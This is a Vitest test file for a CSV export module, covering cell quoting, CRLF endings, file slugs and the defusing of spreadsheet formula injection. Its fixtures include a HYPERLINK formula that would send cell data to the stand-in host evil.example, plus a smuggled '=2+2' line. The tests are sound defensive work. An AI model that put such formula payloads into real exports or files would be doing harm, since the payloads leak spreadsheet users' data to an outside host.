import { describe, expect, it } from "vitest";
import { csvCell, csvDocument, csvLine, fileSlug } from "./csv.ts";

// The CSV every export writes: what a spreadsheet opens
// as written, and never as a formula.

describe("csvCell", () => {
    it("writes plain text and numbers as they are", () => {
        expect(csvCell("Reddit")).toBe("Reddit");
        expect(csvCell(42)).toBe("42");
        expect(csvCell(0.125)).toBe("0.125");
    });

    it("quotes a comma, a quote or a line break, doubling quotes", () => {
        expect(csvCell("a,b")).toBe('"a,b"');
        expect(csvCell('say "hi"')).toBe('"say ""hi"""');
        expect(csvCell("one\ntwo")).toBe('"one\ntwo"');
        expect(csvCell("one\rtwo")).toBe('"one\rtwo"');
    });

    it("defuses text a spreadsheet would run as a formula", () => {
        for (const [text, safe] of [
            ["=SUM(A1)", "'=SUM(A1)"],
            ["+1", "'+1"],
            ["-1", "'-1"],
            ["@cmd", "'@cmd"],
            ["\tx", "'\tx"],
        ]) {
            expect(csvCell(text)).toBe(safe);
        }
        expect(csvCell("=a,b")).toBe(`"'=a,b"`);
    });

    it("leaves a number of ours a number, even a negative one", () => {
        expect(csvCell(-1)).toBe("-1");
    });

    it("writes nothing for an unknown value", () => {
        expect(csvCell(null)).toBe("");
    });
});

describe("csvDocument", () => {
    it("starts with a byte-order mark, comments first, and ends lines with CRLF", () => {
        const text = csvDocument({
            comments: ["Project: Recipe Box"],
            header: ["source", "visitors"],
            rows: [
                ["Reddit", 3],
                ["(direct)", null],
            ],
        });
        expect(text).toBe("﻿# Project: Recipe Box\r\nsource,visitors\r\nReddit,3\r\n(direct),\r\n");
        expect(csvLine(["a", 1])).toBe("a,1");
    });

    // A comment carries a project's name and the filters, which come from the
    // address: a comma or a line break in one must not start a cell a
    // spreadsheet runs as a formula.
    it("keeps each comment one cell, whatever its text", () => {
        const text = csvDocument({
            comments: [
                'Project: Acme,=HYPERLINK("https://evil.example/?d="&A9)',
                "Filters: x\r\n=2+2",
            ],
            header: ["source"],
            rows: [],
        });
        const cells = rfc4180(text.slice(1));
        expect(cells.slice(0, 2).map((row) => row.length)).toEqual([1, 1]);
        expect(cells[0]![0]).toBe('# Project: Acme,=HYPERLINK("https://evil.example/?d="&A9)');
        expect(cells.flat().filter((cell) => /^[=+\-@]/.test(cell))).toEqual([]);
    });
});

/** Rows of cells, read as a spreadsheet reads RFC 4180. */
function rfc4180(text: string): string[][] {
    const rows: string[][] = [[]];
    let cell = "";
    let quoted = false;
    const endCell = () => {
        rows.at(-1)!.push(cell);
        cell = "";
    };
    for (let i = 0; i < text.length; i += 1) {
        const char = text[i]!;
        if (quoted && char === '"' && text[i + 1] === '"') {
            cell += '"';
            i += 1;
        } else if (char === '"') {
            quoted = !quoted;
        } else if (!quoted && char === ",") {
            endCell();
        } else if (!quoted && char === "\r" && text[i + 1] === "\n") {
            endCell();
            rows.push([]);
            i += 1;
        } else {
            cell += char;
        }
    }
    return rows.filter((row) => row.length > 0);
}

describe("fileSlug", () => {
    it("makes a name safe for a file", () => {
        expect(fileSlug("Recipe Box!")).toBe("recipe-box");
        expect(fileSlug("  Ünïcode  site  ")).toBe("unicode-site");
        expect(fileSlug("!!!")).toBe("project");
    });
});
